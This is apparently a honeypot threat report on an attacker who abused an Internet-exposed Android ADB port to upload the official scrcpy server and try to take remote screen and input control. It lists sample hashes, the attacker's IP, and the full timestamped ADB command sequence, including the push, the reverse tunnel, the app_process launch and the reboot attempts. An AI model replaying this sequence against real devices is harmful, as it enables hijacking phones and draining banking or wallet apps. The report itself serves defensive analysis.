# REPORT 04 — Remote Control via `scrcpy-server` v4.1 over ADB

> [!CAUTION]
> Quarantined file, `chmod 400` (`adb_scrcpy_server_deacb991.jar`): **read-only, do not execute**.

---

## 1. Sample identifiers
- **Local file**: `adb_scrcpy_server_deacb991.jar`
- **Size**: `733,706 B`
- **Type**: Android package / JAR (`classes.dex` `2,301,848 B`, built with AGP `9.1.0`, Kotlin)
- **SHA-256**: `deacb991ed2509715160ffdc7907e47b4160eb30d1566217e9047fd5b8850cae`
- **MD5**: `7223f4d0753e9a9ebc43d10c51d01439`

---

## 2. Full session telemetry (`AEGIS // SENTINEL`, porta `5555/tcp`)
- **Attacker IP**: **`190.66.14.226`** (`AS3816 COLOMBIA TELECOMUNICACIONES S.A. ESP BIC`, Mocoa, Colombia)
- **Exact sequence observed**:
  1. `2026-12-04T14:59:58.785Z` — `[CONNECT] ADB:5555` (initial open-port check)
  2. `2026-12-04T15:02:31.998Z` — `[OPEN] shell:echo OK` (shell execution test)
  3. `2026-12-04T15:15:01.494Z` — `[OPEN] shell:` (interactive shell opened)
  4. `2026-12-04T15:15:08.001Z` — `[OPEN] sync:` → `[ADB-PUSH] /data/local/tmp/scrcpy-server.jar,33188` (server upload)
  5. `2026-12-04T15:15:10.848Z` — `[OPEN] reverse:forward:localabstract:scrcpy_357fb426;tcp:27183` (reverse video/input tunnel)
  6. `2026-12-04T15:15:11.315Z` — `[OPEN] localabstract:scrcpy_357fb426`
  7. `2026-12-04T15:15:11.326Z` — `[OPEN] shell:CLASSPATH=/data/local/tmp/scrcpy-server.jar app_process / com.genymobile.scrcpy.Server 4.1 scid=357fb426 log_level=info audio=false tunnel_forward=true`
  8. `2026-12-04T15:15:20.353Z` – `15:15:27.836Z` — 3 consecutive attempts of **`[OPEN] reboot:`** after the video stream failed to start.

---

## 3. Static Analysis & Assessment
- **Binary origin**: official **Genymobile `scrcpy`** server (classes `Lcom/genymobile/scrcpy/Server;`, `Options`, `FakeContext`, `AsyncProcessor`, no backdoor/malware class added).
- **Purpose of the attack**: interactive attack (**not a blind bot**) aimed at **viewing the screen and controlling touch/keyboard** of Android devices with ADB exposed to the Internet (often used to drain banking apps, crypto wallets or to toggle manual settings on TV boxes/phones).
